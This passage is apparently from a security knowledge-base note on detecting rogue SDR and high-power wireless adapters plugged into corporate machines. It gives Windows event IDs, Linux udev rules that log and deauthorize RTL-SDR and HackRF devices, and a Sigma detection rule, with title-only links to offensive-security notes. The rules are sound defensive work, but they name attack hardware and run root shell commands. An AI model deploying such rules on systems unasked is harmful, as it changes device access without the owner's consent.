Adversaries plugging rogue SDRs or high-power Alfa network cards into corporate endpoints leave hardware device installation artifacts across the Windows event log:

* **Windows Security Event ID 6416 (A New External Device Has Been Recognized):** Tracks device hardware IDs (`USB\VID_0BDA&PID_8812` for Realtek Alfa dongles).
* **Linux Kernel Udev Rules:** Automatically detect and disable non-whitelisted RF hardware interfaces:

> [!code-blue] AUDIT_TELEMETRY // LINUX UDEV RULE BLOCKING ROGUE RF INTERFACES (/etc/udev/rules.d/99-block-sdr.rules)
> ```bash
> # Block RTL2832U and HackRF SDR hardware controllers
> ACTION=="add", ATTRS{idVendor}=="0bda", ATTRS{idProduct}=="2838", RUN+="/bin/sh -c 'logger [SECURITY_ALERT] Rogue RTL-SDR Device Inserted; echo 0 > /sys$DEVPATH/authorized'"
> ACTION=="add", ATTRS{idVendor}=="1d50", ATTRS{idProduct}=="6089", RUN+="/bin/sh -c 'logger [SECURITY_ALERT] Rogue HackRF Device Inserted; echo 0 > /sys$DEVPATH/authorized'"
> ```

---

### Production Sigma Rule: Unauthorized Network Adapter Device Insertion

> [!code-blue] SIGMA_RULE // SUSPICIOUS WIRELESS ADAPTER INSERTION ON WORKSTATION
> ```yaml
> title: Unauthorized Wireless Network Interface Installed
> id: 9e32a104-5821-4d1a-8b1e-0192847c2138
> status: production
> description: Detects insertion of external USB network adapters commonly used for wireless bridging or rogue C2
> references:
>     - https://attack.mitre.org/techniques/T1200/
> author: GHOST_NET Cyber Defense Core
> date: 2026-09-27
> logsource:
>     category: driver_load
>     product: windows
> detection:
>     selection:
>         ImageLoaded|contains:
>             - '\rtwlan.sys'
>             - '\athur.sys'
>             - '\airpcap.sys'
>     condition: selection
> fields:
>     - ImageLoaded
>     - Computer
>     - User
> level: high
> ```

---

## 🔗 Neural Synapse Connections
* **Mission Control:** [[Cyber Command Deck|Cyber Command Deck (Master HUD)]]
* **Engagement Board:** [[01 - Offensive Security/Red Team Operations Board|Kill Chain Operations Board]]
* **Initial Access Vectors:** [[01 - Offensive Security/Initial FootHold|Initial Foothold & Web Shells]]
* **Payload Staging:** [[01 - Offensive Security/File Transfer|File Transfer & LOTL Delivery]]
* **Post-Exploit Elevation:** [[01 - Offensive Security/Privilege Escalation|Privilege Escalation (UID 0)]]
* **UI Design System:** [[00 - Tactical UI Library/Tactical UI Component Library|Tactical UI Component Library]]
